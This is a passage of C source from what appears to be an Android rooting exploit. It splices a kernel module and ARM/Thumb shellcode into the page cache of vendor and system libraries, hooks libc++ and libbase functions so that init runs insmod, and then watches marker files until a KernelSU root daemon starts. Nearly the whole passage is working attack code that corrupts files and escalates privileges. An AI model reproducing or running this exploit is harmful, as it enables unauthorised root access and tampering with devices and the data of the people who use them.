    TEMP_FAILURE_RETRY(waitpid(pid, NULL, 0));
    return 0;
}

static const char *detect_ko_target(size_t ko_len) {
#if defined(__aarch64__)
    static const char *const candidates[] = {
        "/vendor/lib64/libbinderdebug.so",
        "/vendor/lib64/libstagefrighthw.so",
        "/vendor/lib64/libstagefright_aidl_bufferpool2.so",
    };
#else
    static const char *const candidates[] = {
        "/vendor/lib/libbinderdebug.so",
        "/vendor/lib/libstagefrighthw.so",
        "/vendor/lib/libstagefright_aidl_bufferpool2.so",
    };
#endif
    /* The ko is spliced over the page cache of the picked vendor file, so it
     * must actually fit: on 32-bit wearables these libs are small, and a
     * 14 KB module needs a big enough host. */
    for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        struct stat st;
        if (stat(candidates[i], &st) == 0 && (size_t)st.st_size >= ko_len)
            return candidates[i];
        printf("ko target candidate %s missing or too small for %zu-byte module\n",
               candidates[i], ko_len);
    }
    return candidates[0];
}

static int hex_to_bytes(const char *hex, uint8_t *out, size_t len) {
    if (strlen(hex) != len * 2) return -1;
    for (size_t i = 0; i < len; i++) {
        unsigned int b;
        if (sscanf(hex + i * 2, "%2x", &b) != 1) return -1;
        out[i] = (uint8_t)b;
    }
    return 0;
}

static void usage(const char *argv0) {
    fprintf(stderr,
            "usage: %s --encap-port N --sender-port N --spi N --aes-key HEX\n", argv0);
}

static int setup(int argc, char **argv) {
    int encap_port = 0, sender_port = 0;
    uint32_t spi = 0;
    uint8_t aes_key[32];
    int have_aes = 0;

    for (int i = 1; i < argc; i++) {
        const char *a = argv[i];
        if (!strcmp(a, "--encap-port") && i + 1 < argc)
            encap_port = atoi(argv[++i]);
        else if (!strcmp(a, "--sender-port") && i + 1 < argc)
            sender_port = atoi(argv[++i]);
        else if (!strcmp(a, "--spi") && i + 1 < argc)
            spi = (uint32_t)strtoul(argv[++i], NULL, 0);
        else if (!strcmp(a, "--aes-key") && i + 1 < argc)
            have_aes = hex_to_bytes(argv[++i], aes_key, sizeof(aes_key)) == 0;
        else { usage(argv[0]); return 2; }
    }
    if (!encap_port || !sender_port || !spi || !have_aes) {
        usage(argv[0]); return 2;
    }

    g_encap_port  = encap_port;
    g_sender_port = sender_port;
    g_spi         = spi;
    g_seq         = 1;
    memcpy(g_aes_key, aes_key, 32);

    const char *ko_target = detect_ko_target(g_ko_len);
    /* spawn_crash_dump passes this path to the spliced helper and patch_ko
     * splices the module into its page cache. */
    libcxx_ko_target = strdup(ko_target);

    /* Mirror the path into the shellcode blob's own 64-byte slot — the blob
     * builds argv[] for execve /vendor/bin/insmod from it at runtime. */
#if defined(__aarch64__)
    char *slot = libcxx_data + libcxx_ko_target_off;
    strncpy(slot, ko_target, 63); slot[63] = '\0';
#else
    char *slot = libcxx_arm_data + libcxx_arm_ko_target_off;
    strncpy(slot, ko_target, 63); slot[63] = '\0';
    slot = libcxx_thumb_data + libcxx_thumb_ko_target_off;
    strncpy(slot, ko_target, 63); slot[63] = '\0';
#endif
    printf("=== setup ===\n");
    printf("found ko_target: %s\n", ko_target);
    printf("encap port: %d\n", encap_port);
    printf("spi: 0x%x\n", spi);
    return 0;
}

static int exploit(void) {
    printf("\n=== exploit (patching files) ===\n");

    int rc = 3;
    if (patch_helper()) goto done;
    if (patch_ko()) goto done;

#if defined(__aarch64__)
    const struct HookShell shells[] = {{
        libcxx_data, libcxx_len, libcxx_start, libcxx_first_inst_copy,
    }};
#else
    /* Both states, ARM first: find_hook_target reports the hook symbol's
     * Thumb bit (st_value bit 0) and patch_hook branches to the blob in
     * the matching state. Grass-class pure-32-bit devices expose both hook
     * symbols as Thumb functions. */
    const struct HookShell shells[] = {{
        libcxx_arm_data, libcxx_arm_len, libcxx_arm_start,
        libcxx_arm_first_inst_copy,
    }, {
        libcxx_thumb_data, libcxx_thumb_len, libcxx_thumb_start,
        libcxx_thumb_first_inst_copy,
    }};
#endif

    int hook_rc = patch_hook(
#if defined(__aarch64__)
        "/system/lib64/libc++.so",
#else
        "/system/lib/libc++.so",
#endif
        "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
        shells, (int)(sizeof(shells) / sizeof(shells[0])), &g_libcxx_r);
    /* Target selection returns 1 before writing. libbase's logging destructor
     * also runs when init reaps an orphan, and may have more executable slack. */
    if (hook_rc == 1)
        hook_rc = patch_hook(
#if defined(__aarch64__)
            "/system/lib64/libbase.so",
#else
            "/system/lib/libbase.so",
#endif
            "_ZN7android4base10LogMessageD1Ev",
            shells, (int)(sizeof(shells) / sizeof(shells[0])), &g_libcxx_r);
    if (hook_rc) goto done;

    rc = 2;
    usleep(50000);

    printf("\n=== init  ===\n");
    createOrphanProcess();

    static const struct {
        const char *path;
        const char *msg;
        int         rc;
    } markers[] = {
        { "/dev/df",    "libc++: loading custom module",                    -1 },
        { "/dev/dfp0",  "blob: init entered shellcode",                     -1 },
        { "/dev/dfp1",  "blob: gate /dev/dfg0 created (insmod attempt)",    -1 },
        { "/dev/dfp2",  "blob: clone parent returning",                     -1 },
        { "/dev/dfp3",  "blob: grandchild execve insmod",                   -1 },
        { "/dev/dfp4",  "blob: retry pass, replaying window",               -1 },
        { "/dev/dfm0",  "kernel module: launching bootstrap",               -1 },
        { "/dev/dfm1",  "bootstrap: loading app preferences file",          -1 },
        { "/dev/dfme0", "bootstrap: ERROR - reading prefs failed",           1 },
        { "/dev/dfm2",  "bootstrap: cloning zygote env",                    -1 },
        { "/dev/dfmw0", "bootstrap: WARNING - clone zygote env failed",     -1 },
        { "/dev/dfm3",  "bootstrap: setting partitions ro",                 -1 },
        { "/dev/dfmw1", "bootstrap: WARNING - set partitions ro failed",    -1 },
        { "/dev/dfm4",  "bootstrap: disabling ksu modules",                 -1 },
        { "/dev/dfme1", "bootstrap: ERROR - disable modules failed",         1 },
        { "/dev/dfm5",  "bootstrap: starting SU daemon",                    -1 },
        { "/dev/dfm6",  "ksud start: SUCCESS",                               0 },
        { "/dev/dfme2", "ksud start: ERROR - ksud nonzero exit",             1 },
    };
    int seen[sizeof(markers)/sizeof(markers[0])] = {0};

    for (int elapsed = 0; elapsed < 10000; elapsed += 10) {
        usleep(10000);
        /* Page-cache patches land as CLEAN pages and decay under memory
         * pressure (confirmed on grass: within ~500 ms of a spawn storm).
         * Re-land ONLY what a pread check proves decayed - a check is a
         * couple of preads, a re-land is one ESP write per 16-byte block.
         * NEVER run the ko re-land storm unconditionally: its ~844 helper
         * spawns stall this loop ~2 s, the hook pages decay meanwhile and
         * the next hook caller executes garbage (watch reboots). */
        re_land_hook_pages();
        if (g_helper_data && page_differs(kCrashDump, 0, g_helper_data,
                                          g_helper_padded)) {
            g_quiet = 1;
            patch_file_cbc(kCrashDump, g_helper_data, g_helper_padded, 0, 0);
            g_quiet = 0;
        }
        if (elapsed >= 500 && elapsed % 100 == 0 && g_ko_patched) {
            /* ko decay check: 4 page samples via the helper bridge
             * (~2.5 ms per spawn). Re-land only when one differs. */
            int decayed = 0;
            for (size_t s = 0; s * 4096 < g_ko_padded && !decayed; s++) {
                uint8_t sample[16];
                off64_t soff = (off64_t)(s * 4096);
                if (read_vendor_content(soff, sample) == 0 &&
                    memcmp(sample, g_ko_patched + s * 4096, 16) != 0)
                    decayed = 1;
            }
            if (decayed) {
                g_quiet = 1;
                g_poke_fn = re_land_hook_pages;
                patch_file_cbc(libcxx_ko_target, g_ko_patched, g_ko_padded,
                               0, 1);
                g_poke_fn = NULL;
                g_quiet = 0;
            }
        }
        for (size_t j = 0; j < sizeof(markers)/sizeof(markers[0]); j++) {
            if (!seen[j] && access(markers[j].path, F_OK) == 0) {
                seen[j] = 1;
                printf("%s\n", markers[j].msg);
                if (markers[j].rc >= 0) { rc = markers[j].rc; goto done; }
            }
        }
    }
    printf("timeout: ERROR - check logcat & dmesg\n");
done:
    if (rc == 3) printf("patch: ERROR - failed to patch files\n");
    return rc;
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (setup(argc, argv) != 0) return 2;
    int rc = exploit();
    cleanup();
    return rc;
}
